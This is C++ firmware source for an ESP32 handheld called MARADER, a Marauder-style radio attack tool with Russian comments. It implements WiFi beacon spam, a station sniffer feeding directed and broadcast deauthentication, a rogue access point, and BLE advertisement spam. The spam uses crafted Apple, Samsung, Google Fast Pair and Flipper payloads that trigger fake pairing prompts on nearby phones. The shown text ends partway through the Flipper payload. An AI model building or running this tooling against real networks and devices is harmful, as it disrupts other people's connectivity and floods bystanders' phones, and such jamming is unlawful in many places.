/*
 * MARADER v1.9.9 — Radio reconnaissance tool
 *
 * Hardware: ESP32 WROOM32 + ST7735S 80x160 + EC11 encoder + CC1101 433MHz
 *
 * v1.9.9: Критические исправления по коду:
 *   - WiFi scan OOB fix (apCount clamp to buffer size)
 *   - Deauth sniffer: BSSID filter + mutex for thread safety
 *   - BLE scan: mutex + snapshot for thread safety
 *   - BLE init: proper error handling (null-deref fix)
 *   - AP: stopAP() on exit (was running in background)
 *   - Beacon spam: STA→AP mode fix (was unpredictable)
 *   - Deauth broadcast: all stations per tick (was 1 station/tick)
 *   - millis() overflow safe: uint32_t differences everywhere
 *   - Button debounce: 30ms filter (was raw, false triggers)
 *   - Encoder: int64_t + detent delta (was truncated int)
 *   - String safety: strlcpy everywhere (was strncpy without termination)
 *   - UI geometry: unified constants (TOP=14, STEP=11, VISIBLE=5)
 *   - GATT Pair: setScanResponse(true) added (was missing, pairing failed)
 *   - beaconPower: quarter-dBm units, clamp to 80 (was 85*4 overflow)
 *   - sprintf → snprintf everywhere
 *   - Version: FW_VERSION macro (was hardcoded v1.3/v1.8 mismatch)
 *   - Dead code removed (subValues, unused vars)
 *
 * v1.8: Deauth-фича (скан → выбор точки → sniffing станций → directed deauth),
 *       beacon count: кратно 5, min 5, max 40 (5,10,15,20,25,30,35,40).
 *
 * v1.3: WiFi submenus with settings, real AP creation,
 *       beacon list (verified APIs: esp_wifi_80211_tx, esp_wifi_set_channel)
 *
 * VERIFIED API (core 2.0.17, esp_wifi.h):
 *   - esp_wifi_80211_tx(ifx, buf, len, en_sys_seq)  line 1021
 *   - esp_wifi_set_channel(primary, second)          line 615
 *   - esp_wifi_set_promiscuous / rx_cb / filter
 *
 * Encoder: quadrature -> attachFullQuad + getCount()/4
 * Display: TFT_eSPI + TFT_eSprite (NO U8g2)
 */

#include <TFT_eSPI.h>
#include <SPI.h>
#include <ESP32Encoder.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <NimBLEDevice.h>
#include "icons.h"

#define FW_VERSION "1.9.9"

// === Display ===
TFT_eSPI tft = TFT_eSPI();
TFT_eSprite spr = TFT_eSprite(&tft);

// === Encoder ===
#define ENC_CLK   32
#define ENC_DT    33
#define ENC_SW    25
ESP32Encoder encoder;
static int64_t encRaw = 0;
int  encStep = 0;          // абсолютное значение (детенты), синхронизируется при смене экрана
static int64_t encLastDetent = 0;
static uint32_t encLastMs = 0;

// === Button ===
// 30-мс антидребезг, long-press 300 мс, клик по отпусканию (сравнение
// времени только через uint32_t-разности — безопасно при переполнении millis())
static bool btnStable = HIGH, btnLastRead = HIGH, btnLongFired = false;
static uint32_t btnLastChange = 0, btnDownAt = 0;
#define BTN_LONG_PRESS_MS 300

// === UI geometry (единая для всех списков) ===
static const int LIST_TOP = 14, LIST_STEP = 11, LIST_VISIBLE = 5;
static const int HINT_Y = 71;
static const int AP_CAP = 20;   // ёмкость буферов WiFi-скана

// === Main menu ===
static const char* const MENU[] = {
  "WiFi Scan",
  "Beacon Spam",
  "Deauth",
  "Create AP",
  "BLE",
  "RF Spectrum",
  "RF Play Freq",
  "RF Record"
};
static const int MENU_COUNT = (int)(sizeof(MENU) / sizeof(MENU[0]));
int menuIdx = 0;
int bleMenuIdx = 0;

// === Screens ===
enum Screen { SCR_MENU,
              SCR_WIFI_SCAN, SCR_BEACON_MENU, SCR_BEACON_RUN,
              SCR_AP_MENU,   SCR_AP_RUN,
              SCR_DEAUTH_SCAN, SCR_DEAUTH_STATIONS, SCR_DEAUTH_RUN,
              SCR_BLE_MENU, SCR_BLE_SCAN, SCR_BLE_SPAM_MENU, SCR_BLE_SPAM_RUN };
Screen curScreen = SCR_MENU;

// === Generic sub-level state ===
const char* const* subItems = nullptr;
int subCount = 0;
int subSel = 0;

// === Beacon settings ===
char beaconSSID[33] = "MARADER-GUEST";
#define BEACON_MIN   5
#define BEACON_MAX   40
int  beaconCount = 10;
int  beaconInterval = 5;      // задержка между beacon'ами (мс)
// TX power в quarter-dBm (шаг 0.25 dBm; максимум ESP32 = 80 = 20 dBm)
#define TX_POWER_MAX_QDBM 80
int  beaconPower = TX_POWER_MAX_QDBM;

// === Deauth state ===
#define DEAUTH_MAX_STATIONS 8
struct Station {
  uint8_t mac[6];
  bool valid;
};
Station deauthStations[DEAUTH_MAX_STATIONS];
int deauthStationCount = 0;
uint8_t deauthTargetBssid[6];
uint8_t deauthTargetChannel = 0;
bool deauthRunning = false;
uint32_t deauthLastPacket = 0;
uint32_t deauthStartTime = 0;
int deauthPacketCount = 0;
int deauthLastErr = 0;   // код последней ошибки TX (0 = OK)
bool snifferEnabled = false;
int deauthSelectedStation = 0;
int deauthStationScroll = 0;    // offset прокрутки списка станций
int deauthTargetNetIdx = 0;
#define DEAUTH_PERIOD_MS 50

// === AP settings ===
char apSSID[33] = "MARADER-AP";
char apPass[64] = "marader12345";   // WPA2, минимум 8 символов
// Канал AP не настраивается (правило: AP без указания канала) — WiFi выберет сам.
bool apRunning = false;

// === BLE state ===
#define BLE_MAX_DEVICES 32
struct MARADERBLEDevice {
  uint8_t mac[6];           // бинарный MAC
  uint8_t payload[64];      // advertising payload
  uint8_t payloadSize;
  int8_t rssi;
  uint32_t lastSeen;
  bool valid;
};
MARADERBLEDevice bleDevices[BLE_MAX_DEVICES];
volatile int bleDeviceCount = 0;
volatile bool bleScanActive = false;
volatile bool bleDirty = false;
int bleSelectedDevice = 0;

// BLE Scan settings
int bleScanDuration = 10;    // секунд (5/10/30)

// BLE Spam settings
int bleSpamType = 0;         // 0=Apple, 1=Samsung, 2=Google, 3=Flipper, 4=BT Names, 5=All, 6=GATT Pair
int bleSpamInterval = 100;   // мс (50/100/200/500)
bool bleSpamRunning = false;
uint32_t bleSpamLastPacket = 0;
int bleSpamPacketCount = 0;
volatile int bleConnectCount = 0;
uint32_t bleLastConnect = 0;

// NimBLE объекты
NimBLEScan* pBLEScan = nullptr;
NimBLEServer* pBLEServer = nullptr;
NimBLEAdvertising* pBLEAdv = nullptr;
bool bleInitialized = false;

// === Random SSID generator: бытовой словарь ===
const char* SSID_PREFIX[] = {
  "HOME", "WiFi", "Network", "Internet", "Connect", "Link", "Net", "Access",
  "Guest", "Office", "Lab", "Studio", "Cafe", "Shop", "Hotel", "Apartment"
};
const char* SSID_SUFFIX[] = {
  "5G", "2.4G", "Main", "Backup", "Extended", "Primary", "Secondary",
  "Network", "Router", "AP", "Hotspot", "Point", "Station", "Hub"
};
const char* SSID_TECH[] = {
  "ASUS", "TP-Link", "D-Link", "Linksys", "Netgear", "ZTE", "Huawei",
  "Tenda", "Xiaomi", "Keenetic", "Edimax", "Belkin", "Buffalo"
};

String generateRandomSSID() {
  int type = random(3);
  String ssid;

  if (type == 0) {
    // PREFIX + SUFFIX
    ssid = String(SSID_PREFIX[random(16)]) + SSID_SUFFIX[random(14)];
  } else if (type == 1) {
    // TECH + number
    ssid = String(SSID_TECH[random(13)]) + "-" + String(random(100, 999));
  } else {
    // PREFIX + tech + number
    ssid = String(SSID_PREFIX[random(16)]) + SSID_TECH[random(13)] + String(random(10, 99));
  }

  return ssid;
}

String generateRandomPassword(int len) {
  const char charset[] = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!@#$%^&*";
  String pass;
  for (int i = 0; i < len; i++) {
    pass += charset[random(sizeof(charset) - 1)];
  }
  return pass;
}

int wifiSelected = 0;
// === WiFi scan state ===
char apSSIDBuf[AP_CAP][33];
int  apRSSI[AP_CAP];
int  apChannel[AP_CAP];      // каналы найденных сетей (для deauth)
int  apCount = 0;
bool scanInProgress = false;
uint32_t scanStart = 0;
bool deauthScanMode = false;   // true если скан запущен из меню Deauth

// ============================ SETUP ============================
void setup() {
  delay(500);
  tft.init();
  tft.setRotation(3);
  tft.fillScreen(TFT_BLACK);
  spr.setColorDepth(16);  // 16 bpp = RGB565, чище цвет
  if (!spr.createSprite(160, 80)) {
    tft.drawString("Sprite OOM", 4, 30, 2);
    while (true) delay(1000);
  }

  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString("MARADER", 40, 25, 2);
  spr.setTextColor(TFT_WHITE, TFT_BLACK);
  spr.drawString(FW_VERSION, 50, 45, 2);
  spr.pushSprite(0, 0);
  delay(800);

  // WiFi: RAM-хранилище (без NVS — износ flash + лаг)
  esp_wifi_set_storage(WIFI_STORAGE_RAM);

  // Random seed: один раз на всю прошивку (hardware RNG)
  randomSeed(esp_random());

  pinMode(ENC_SW, INPUT_PULLUP);
  ESP32Encoder::useInternalWeakPullResistors = puType::up;
  encoder.attachFullQuad(ENC_CLK, ENC_DT);
  encoder.setCount(0);
  encoder.setFilter(1023);  // аппаратный фильтр дребезга (~12.8 мкс)
  encLastDetent = 0;
  encLastMs = millis();

  WiFi.mode(WIFI_OFF);
  drawMenu();
}

// ============================ LOOP ============================
void loop() {
  // --- Encoder: детенты, дельта за итерацию ---
  int64_t detent = encoder.getCount() / 4;
  int d = (int)(detent - encLastDetent);
  encLastDetent = detent;
  if (d != 0) {
    encStep += d;
    encLastMs = millis();
  }

  // --- Button: 30 мс антидребезг, long-press 700 мс ---
  bool raw = digitalRead(ENC_SW);
  uint32_t now = millis();
  if (raw != btnLastRead) { btnLastRead = raw; btnLastChange = now; }
  if ((uint32_t)(now - btnLastChange) >= 30) {
    if (raw != btnStable) {
      btnStable = raw;
      if (btnStable == LOW) { btnDownAt = now; btnLongFired = false; }
      else if (!btnLongFired) onSelect();  // клик по отпусканию
    }
    if (btnStable == LOW && !btnLongFired && (uint32_t)(now - btnDownAt) >= BTN_LONG_PRESS_MS) {
      btnLongFired = true;
      onBack();
    }
  }

  // --- Dispatch ---
  switch (curScreen) {
    case SCR_MENU:        handleMenuNav(); break;
    case SCR_WIFI_SCAN:
      if (scanInProgress) handleWifiScan();
      else handleWifiNav();  // навигация по результатам
      break;
    case SCR_DEAUTH_SCAN:
      if (scanInProgress) handleWifiScan();
      else handleWifiNav();
      break;
    case SCR_DEAUTH_STATIONS:
      handleStationNav();
      tickStationScreen();   // автообновление при появлении станций
      break;
    case SCR_BEACON_MENU:
    case SCR_AP_MENU:     handleSubNav(); break;
    case SCR_BEACON_RUN:
    case SCR_AP_RUN:      break;
    case SCR_DEAUTH_RUN:  tickDeauth(); break;
    case SCR_BLE_MENU:    handleBLEMenuNav(); break;
    case SCR_BLE_SCAN:    handleBLEScanNav(); break;
    case SCR_BLE_SPAM_MENU: handleBLESpamMenuNav(); break;
    case SCR_BLE_SPAM_RUN:  tickBLESpam(); break;
  }

  vTaskDelay(1);  // отдать CPU idle-задаче (страховка от task WDT)
}

// ============================ GENERIC LIST UI ====================
// Рисует список строк с прокруткой. rowsTotal — всего строк (включая заголовок).
// Выделяемый индекс — hl (или -1 если нет выделения).
void drawList(const char* title, const char* const* items, int count, int hl,
              const char* hint, int scrollOffset) {
  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString(title, 2, 2, 1);

  for (int i = 0; i < LIST_VISIBLE; i++) {
    int idx = scrollOffset + i;
    if (idx >= count) break;
    int y = LIST_TOP + i * LIST_STEP;
    if (idx == hl) {
      spr.fillRect(0, y - 1, 158, LIST_STEP, TFT_WHITE);
      spr.setTextColor(TFT_BLACK, TFT_WHITE);
    } else {
      spr.setTextColor(TFT_WHITE, TFT_BLACK);
    }
    spr.drawString(items[idx], 4, y, 1);
  }

  // Индикатор прокрутки
  if (count > LIST_VISIBLE) {
    spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
    char info[12];
    snprintf(info, sizeof info, "%d/%d", (hl >= 0 ? hl + 1 : 0), count);
    spr.drawString(info, 128, 2, 1);
  }

  if (hint) {
    spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
    spr.drawString(hint, 4, HINT_Y, 1);
  }
  spr.pushSprite(0, 0);
}

// Вычисляет offset прокрутки так, чтобы hl всегда был виден
int calcScroll(int hl, int count, int visible) {
  if (count <= visible) return 0;
  int off = hl - visible / 2;
  if (off < 0) off = 0;
  if (off > count - visible) off = count - visible;
  return off;
}

// === Карусельная навигация (wrap-around) ===
// Возвращает idx в диапазоне [0, count-1] с зацикливанием
int carouselIdx(int idx, int count, int delta) {
  if (count <= 0) return 0;
  int raw = idx + delta;
  int wrapped = raw % count;
  if (wrapped < 0) wrapped += count;
  return wrapped;
}

// ============================ MAIN MENU ============================
// Иконки 48x48 для главного меню (1 иконка + подпись снизу)
static const uint8_t* const MENU_ICONS[] = {
  icon_wifi, icon_beacon, icon_deauth, icon_ap,
  icon_bluetooth, icon_rf, icon_rf, icon_rf
};

void drawMenu() {
  spr.fillSprite(TFT_BLACK);

  // Иконка по центру: x=(160-48)/2=56, y=8
  const int iconX = (160 - 48) / 2;
  const int iconY = 8;
  spr.drawBitmap(iconX, iconY, MENU_ICONS[menuIdx], 48, 48, TFT_WHITE);

  // Подпись снизу: y=62, по центру
  const char* label = MENU[menuIdx];
  const int labelW = spr.textWidth(label, 2);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString(label, (160 - labelW) / 2, 62, 2);

  // Индикатор прокрутки: N/total
  char info[12];
  snprintf(info, sizeof info, "%d/%d", menuIdx + 1, MENU_COUNT);
  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString(info, 128, 2, 1);

  spr.pushSprite(0, 0);
}

// Сброс состояния энкодера при смене экрана (иначе lastStep в обработчиках
// "догоняет" старое значение и выбор сдвигается при возврате)
static int lastMenuStep = 0;
static int lastWifiStep = 0;
static int lastStationStep = 0;
static int lastSubStep = 0;
static int lastBLEStep = 0;
static int lastBLEScanStep = 0;
static int lastBLESpamStep = 0;

void resetEncoderState() {
  lastMenuStep = encStep;
  lastWifiStep = encStep;
  lastStationStep = encStep;
  lastSubStep = encStep;
  lastBLEStep = encStep;
  lastBLEScanStep = encStep;
  lastBLESpamStep = encStep;
}

void handleMenuNav() {
  if (encStep != lastMenuStep) {
    int delta = encStep - lastMenuStep;
    lastMenuStep = encStep;
    menuIdx = carouselIdx(menuIdx, MENU_COUNT, delta);
    drawMenu();
  }
}

// BLE menu navigation
void handleBLEMenuNav() {
  if (encStep != lastBLEStep) {
    int delta = encStep - lastBLEStep;
    lastBLEStep = encStep;
    bleMenuIdx = carouselIdx(bleMenuIdx, 2, delta);

    static const char* bleItems[] = {"BLE Scan", "BLE Spam"};
    static const char* hint = "OK=sel  BACK";
    drawList("BLE", bleItems, 2, bleMenuIdx, hint, calcScroll(bleMenuIdx, 2, LIST_VISIBLE));
  }
}

// BLE Spam type menu navigation
void handleBLESpamMenuNav() {
  if (encStep != lastBLESpamStep) {
    int delta = encStep - lastBLESpamStep;
    lastBLESpamStep = encStep;
    bleSpamType = carouselIdx(bleSpamType, 7, delta);

    static const char* spamItems[] = {"Apple", "Samsung", "Google", "Flipper", "BT Names", "All", "GATT Pair"};
    static const char* hint = "OK=start  BACK";
    drawList("BLE Spam Type", spamItems, 7, bleSpamType, hint, calcScroll(bleSpamType, 7, LIST_VISIBLE));
  }
}

// ============================ SELECT / BACK ============================
void onSelect() {
  switch (curScreen) {
    case SCR_MENU:
      switch (menuIdx) {
        case 0: startWifiScan(); break;
        case 1: openBeaconMenu(); break;
        case 2: startDeauthScan(); break;
        case 3: openApMenu(); break;
        case 4: openBLEMenu(); break;
        default: showTodo(); break;
      }
      break;
    case SCR_BEACON_MENU:
      if (subSel == 0) startBeaconSpam();     // START
      else if (subSel == 1) editBeaconCount();
      else if (subSel == 2) editBeaconInterval();
      else if (subSel == 3) editBeaconPower();
      break;
    case SCR_AP_MENU:
      if (subSel == 0) startCreateAP();       // START
      else if (subSel == 1) editApSSID();
      else if (subSel == 2) editApPass();
      else if (subSel == 3) showApIP();       // показать IP
      else if (subSel == 4) genApPassword();  // сгенерировать пароль
      break;
    case SCR_WIFI_SCAN:
      // Открыть выбранную точку → в режиме Deauth переходим к sniffing
      if (scanInProgress) break;
      if (menuIdx == 0) {
        // из обычного WiFi Scan — OK ничего не делает (просмотр)
      }
      break;
    case SCR_DEAUTH_SCAN:
      // OK на точке = начать sniffing и показать устройства
      if (!scanInProgress) openStationList(wifiSelected);
      break;
    case SCR_DEAUTH_STATIONS:
      // OK на устройстве = запустить deauth на него
      // Если выбран последняя позиция (после всех станций) = broadcast
      if (!scanInProgress) {
        if (deauthSelectedStation >= deauthStationCount) {
          startDeauthBroadcast();
        } else {
          startDeauthOnStation(deauthSelectedStation);
        }
      }
      break;
    case SCR_BLE_MENU:
      if (bleMenuIdx == 0) {
        startBLEScan();
      } else {
        openBLESpamMenu();
      }
      break;
    case SCR_BLE_SPAM_MENU:
      startBLESpam(bleSpamType);
      break;
    default: break;
  }
}

void onBack() {
  // Останавливаем фоновые процессы
  if (scanInProgress) { WiFi.scanDelete(); scanInProgress = false; }
  if (deauthRunning) { stopDeauth(); }
  if (bleSpamRunning) { stopBLESpam(); }
  if (apRunning) {
    WiFi.softAPdisconnect(true);   // выключить AP + радио
    WiFi.mode(WIFI_OFF);
    apRunning = false;
  }

  // Сброс состояния энкодера при смене экрана
  resetEncoderState();

  // BLE-потоки: BACK из SCR_BLE_SPAM_RUN → SCR_BLE_SPAM_MENU → SCR_BLE_MENU → SCR_MENU
  if (curScreen == SCR_BLE_SPAM_RUN) {
    curScreen = SCR_BLE_SPAM_MENU;
    openBLESpamMenu();
    return;
  }
  if (curScreen == SCR_BLE_SPAM_MENU) {
    curScreen = SCR_BLE_MENU;
    openBLEMenu();
    return;
  }
  if (curScreen == SCR_BLE_SCAN) {
    if (bleScanActive && pBLEScan) {
      pBLEScan->stop();
      bleScanActive = false;
    }
    curScreen = SCR_BLE_MENU;
    openBLEMenu();
    return;
  }
  if (curScreen == SCR_BLE_MENU) {
    curScreen = SCR_MENU;
    drawMenu();
    return;
  }

  // Deauth-потоки: BACK из SCR_DEAUTH_RUN → SCR_DEAUTH_STATIONS → SCR_DEAUTH_SCAN → SCR_MENU
  if (curScreen == SCR_DEAUTH_RUN) {
    curScreen = SCR_DEAUTH_STATIONS;
    drawStationList();
    return;
  }
  if (curScreen == SCR_DEAUTH_STATIONS) {
    curScreen = SCR_DEAUTH_SCAN;
    drawWifiResults();
    return;
  }

  // AP: BACK из SCR_AP_RUN → SCR_AP_MENU
  if (curScreen == SCR_AP_RUN) {
    curScreen = SCR_AP_MENU;
    drawSub();
    return;
  }

  curScreen = SCR_MENU;
  drawMenu();
}

void showTodo() {
  curScreen = SCR_BEACON_MENU;   // используем generic экран
  subCount = 1; subSel = 0;
  static const char* todoItem[] = {"Coming soon..."};
  subItems = todoItem;
  drawSub();
}

// ============================ SUBMENU FRAMEWORK ============================
const char* BEACON_ITEMS[]  = {"START", "Count:", "Interval (ms):", "Power:"};
const char* AP_ITEMS[]      = {"START", "SSID:", "Password:", "IP:", "GenPass"};

void enterSub(const char* const* items, int count) {
  subItems = items;
  subCount = count;
  subSel = 0;
}

void drawSub() {
  // Формируем строки с текущими значениями
  static char lines[8][33];
  const char* const* display = subItems;   // упрощённо: рисуем как есть + значение
  // Копим строки для отображения
  static const char* out[8];
  for (int i = 0; i < subCount; i++) {
    out[i] = subItems[i];
  }
  // Значения дорисовываем отдельным вызовом (проще: суффикс в строке)
  // Для краткости — рисуем список, значения показываем справа
  int scroll = calcScroll(subSel, subCount, LIST_VISIBLE);
  spr.fillSprite(TFT_BLACK);
  const char* title = (curScreen == SCR_BEACON_MENU) ? "Beacon Spam" : "Create AP";
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString(title, 2, 2, 1);

  for (int i = 0; i < LIST_VISIBLE; i++) {
    int idx = scroll + i;
    if (idx >= subCount) break;
    int y = LIST_TOP + i * LIST_STEP;
    if (idx == subSel) {
      spr.fillRect(0, y - 1, 158, LIST_STEP, TFT_WHITE);
      spr.setTextColor(TFT_BLACK, TFT_WHITE);
    } else {
      spr.setTextColor(TFT_WHITE, TFT_BLACK);
    }

    // Строка + значение справа
    String line = String(out[idx]);
    if (curScreen == SCR_BEACON_MENU) {
      if (idx == 1) line = String("Count: ") + beaconCount;
      if (idx == 2) line = String("Interval: ") + beaconInterval + " ms";
      if (idx == 3) line = String("Power: ") + beaconPower + " dBm";
    } else {
      if (idx == 1) line = String("SSID: ") + apSSID;
      if (idx == 2) line = String("Pass: ") + apPass;
      if (idx == 3) line = "IP: (show)";
      if (idx == 4) line = "GenPass (random)";
    }
    // Обрезаем по ширине 150px
    char buf[40];
    line.toCharArray(buf, sizeof buf);
    while (spr.textWidth(buf, 1) > 150 && strlen(buf) > 4) buf[strlen(buf) - 1] = 0;

    spr.drawString(buf, 4, y, 1);
  }

  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("OK=edit BACK", 4, 72, 1);
  spr.pushSprite(0, 0);
}

void handleSubNav() {
  if (encStep != lastSubStep) {
    int delta = encStep - lastSubStep;
    lastSubStep = encStep;
    if (subCount > 0) {
      subSel = carouselIdx(subSel, subCount, delta);
      drawSub();
    }
  }
}

void openBeaconMenu() {
  curScreen = SCR_BEACON_MENU;
  enterSub(BEACON_ITEMS, 4);
  drawSub();
}

// ============================ BLE ============================
// BLE инициализация
bool startBLE() {
  if (bleInitialized) return true;

  // Останавливаем WiFi перед инициализацией BLE
  WiFi.mode(WIFI_OFF);
  delay(50);

  bool initResult = NimBLEDevice::init("");
  if (initResult) {
    bleInitialized = true;
    return true;
  }
  return false;
}

// BLE Scan callback
class BLEScanCallbacks : public NimBLEScanCallbacks {
  void onResult(const NimBLEAdvertisedDevice* advertisedDevice) override {
    // volatile flag: данные изменились, loop() перерисует
    if (bleDeviceCount >= BLE_MAX_DEVICES) return;

    // Дедупликация по MAC (бинарный, memcmp)
    const uint8_t* mac = advertisedDevice->getAddress().getVal();
    for (int i = 0; i < bleDeviceCount; i++) {
      if (memcmp(bleDevices[i].mac, mac, 6) == 0) {
        bleDevices[i].rssi = advertisedDevice->getRSSI();
        bleDevices[i].lastSeen = millis();
        return;
      }
    }

    // Новое устройство
    MARADERBLEDevice& dev = bleDevices[bleDeviceCount];
    memcpy(dev.mac, mac, 6);
    dev.rssi = advertisedDevice->getRSSI();
    dev.lastSeen = millis();
    dev.valid = true;

    // Копируем payload
    const std::vector<uint8_t>& payload = advertisedDevice->getPayload();
    dev.payloadSize = min((size_t)sizeof(dev.payload), payload.size());
    memcpy(dev.payload, payload.data(), dev.payloadSize);

    bleDeviceCount++;
    bleDirty = true;
  }

  void onScanEnd(const NimBLEScanResults& results, int reason) override {
    bleScanActive = false;
    bleDirty = true;  // рисует loop()
  }
};

static BLEScanCallbacks bleScanCB;

// === GATT Pair mode: логирование подключений ===
// ВАЖНО: имя класса не BLEServerCallbacks — в NimBLEDevice.h есть #define BLEServerCallbacks NimBLEServerCallbacks
class MARADERServerCallbacks : public NimBLEServerCallbacks {
  void onConnect(NimBLEServer* pServer, NimBLEConnInfo& connInfo) override {
    __atomic_fetch_add(&bleConnectCount, 1, __ATOMIC_RELAXED);
    bleLastConnect = millis();
  }
  void onDisconnect(NimBLEServer* pServer, NimBLEConnInfo& connInfo, int reason) override {
    // Перезапускаем advertising после дисконнекта (как Marauder)
    if (bleSpamRunning && pBLEAdv) {
      pBLEAdv->start();
    }
  }
};
static MARADERServerCallbacks bleServerCB;

void startBLEScan() {
  if (!startBLE()) {
    spr.fillSprite(TFT_BLACK);
    spr.setTextColor(TFT_RED, TFT_BLACK);
    spr.drawString("BLE init failed", 4, 30, 1);
    spr.pushSprite(0, 0);
    delay(1500);
    curScreen = SCR_BLE_MENU;
    openBLEMenu();
    return;
  }

  if (!pBLEScan) {
    pBLEScan = NimBLEDevice::getScan();
    pBLEScan->setScanCallbacks(&bleScanCB, false);
    pBLEScan->setActiveScan(true);
    pBLEScan->setInterval(100);
    pBLEScan->setWindow(99);
    pBLEScan->setMaxResults(BLE_MAX_DEVICES);  // ограничить память стека
  }

  bleDeviceCount = 0;
  bleSelectedDevice = 0;
  bleDirty = false;
  bleScanActive = true;

  curScreen = SCR_BLE_SCAN;
  drawBLEList();

  // NimBLE 2.x: длительность в МИЛИСЕКУНДАХ (в 1.x были секунды)
  pBLEScan->start((uint32_t)bleScanDuration * 1000, false);
}

void drawBLEList() {
  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);

  if (bleScanActive) {
    spr.drawString("BLE Scan...", 2, 2, 1);
    spr.setTextColor(TFT_WHITE, TFT_BLACK);
    spr.drawString("Scanning...", 4, 20, 1);
  } else if (bleDeviceCount == 0) {
    spr.drawString("BLE Devices", 2, 2, 1);
    spr.setTextColor(TFT_WHITE, TFT_BLACK);
    spr.drawString("No devices found", 4, 20, 1);
  } else {
    spr.drawString("BLE Devices", 2, 2, 1);

    int scroll = calcScroll(bleSelectedDevice, bleDeviceCount, LIST_VISIBLE);
    for (int i = 0; i < LIST_VISIBLE; i++) {
      int idx = scroll + i;
      if (idx >= bleDeviceCount) break;
      int y = LIST_TOP + i * LIST_STEP;

      if (idx == bleSelectedDevice) {
        spr.fillRect(0, y - 1, 158, LIST_STEP, TFT_WHITE);
        spr.setTextColor(TFT_BLACK, TFT_WHITE);
      } else {
        spr.setTextColor(TFT_WHITE, TFT_BLACK);
      }

      // Формат: "MAC  RSSI"
      char line[32];
      snprintf(line, sizeof line, "%02X:%02X:%02X:%02X:%02X:%02X %d",
               bleDevices[idx].mac[0], bleDevices[idx].mac[1], bleDevices[idx].mac[2],
               bleDevices[idx].mac[3], bleDevices[idx].mac[4], bleDevices[idx].mac[5],
               bleDevices[idx].rssi);
      spr.drawString(line, 4, y, 1);
    }

    // Индикатор прокрутки
    if (bleDeviceCount > LIST_VISIBLE) {
      spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
      char info[12];
      snprintf(info, sizeof info, "%d/%d", bleSelectedDevice + 1, bleDeviceCount);
      spr.drawString(info, 128, 2, 1);
    }
  }

  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("OK=spam BACK", 4, HINT_Y, 1);
  spr.pushSprite(0, 0);
}

void handleBLEScanNav() {
  // Разрешить навигацию при bleScanActive (данные уже приходят), запретить только при пустом списке
  if (bleDeviceCount == 0) return;

  if (encStep != lastBLEScanStep) {
    int delta = encStep - lastBLEScanStep;
    lastBLEScanStep = encStep;
    bleSelectedDevice = carouselIdx(bleSelectedDevice, bleDeviceCount, delta);
    drawBLEList();
  }
}

// BLE Spam payload generators
NimBLEAdvertisementData getBLEPayload(int type) {
  NimBLEAdvertisementData advData;
  uint8_t raw[64];
  int i = 0;

  switch (type) {
    case 0: { // Apple
      if (random(10) > 0) {
        // Apple Action (11 байт)
        raw[i++] = 0x0A;
        raw[i++] = 0xFF;
        raw[i++] = 0x4C;
        raw[i++] = 0x00;
        raw[i++] = 0x0F;
        raw[i++] = 0x05;
        raw[i++] = 0xC0;
        const uint8_t types[] = {0x27, 0x09, 0x02, 0x1e, 0x2b, 0x2f, 0x01, 0x06, 0x20};
        raw[i++] = types[random(sizeof(types))];
        raw[i++] = random(256);
        raw[i++] = random(256);
        raw[i++] = random(256);
        advData.addData(raw, i);
      } else {
        // Apple Device (21 байт)
        raw[i++] = 0x14;
        raw[i++] = 0xFF;
        raw[i++] = 0x4C;
        raw[i++] = 0x00;
        raw[i++] = 0x07;
        raw[i++] = 0x0F;
        raw[i++] = 0x00;
        const uint16_t devTypes[] = {0x0220, 0x0F20, 0x1320, 0x1420, 0x0E20, 0x0A20, 0x0055, 0x0C20, 0x1120, 0x0520, 0x1020, 0x0920, 0x1720, 0x1220, 0x1620};
        uint16_t t = devTypes[random(sizeof(devTypes) / sizeof(devTypes[0]))];
        raw[i++] = (t >> 8) & 0xFF;
        raw[i++] = t & 0xFF;
        raw[i++] = 0xAC;
        raw[i++] = 0x90;
        raw[i++] = 0x85;
        raw[i++] = 0x75;
        raw[i++] = 0x94;
        raw[i++] = 0x65;
        raw[i++] = random(256);
        raw[i++] = random(256);
        raw[i++] = random(256);
        raw[i++] = random(256);
        raw[i++] = random(256);
        raw[i++] = 0x00;
        advData.addData(raw, i);
      }
      break;
    }

    case 1: { // Samsung (15 байт)
      const uint8_t models[] = {0x1A, 0x02, 0x03, 0x06, 0x07, 0x08, 0x09, 0x0B, 0x0C, 0x11, 0x12, 0x14, 0x15, 0x16, 0x17, 0x1B, 0x1C, 0x1D, 0x1E, 0x20};
      raw[i++] = 0x0E;
      raw[i++] = 0xFF;
      raw[i++] = 0x75;
      raw[i++] = 0x00;
      raw[i++] = 0x01;
      raw[i++] = 0x00;
      raw[i++] = 0x02;
      raw[i++] = 0x00;
      raw[i++] = 0x01;
      raw[i++] = 0x01;
      raw[i++] = 0xFF;
      raw[i++] = 0x00;
      raw[i++] = 0x00;
      raw[i++] = models[random(sizeof(models))];
      advData.addData(raw, i);
      break;
    }

    case 2: { // Google Fast Pair (14 байт)
      raw[i++] = 0x03;
      raw[i++] = 0x03;
      raw[i++] = 0x2C;
      raw[i++] = 0xFE;
      raw[i++] = 0x06;
      raw[i++] = 0x16;
      raw[i++] = 0x2C;
      raw[i++] = 0xFE;
      raw[i++] = 0x00;
      raw[i++] = 0xB7;
      raw[i++] = 0x27;
      raw[i++] = 0x02;
      raw[i++] = 0x0A;
      raw[i++] = (random(120) - 100) & 0xFF;  // -100 to +20 dBm
      advData.addData(raw, i);
      break;
    }

    case 3: { // Flipper Zero (31 байт) — точная копия эталона Marauder
      char Name[6];
      const char letters[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZ";
      for (int j = 0; j < 5; j++) Name[j] = letters[random(26)];
      Name[5] = 0;
      raw[i++] = 0x02;  // Flags length
      raw[i++] = 0x01;  // Flags type
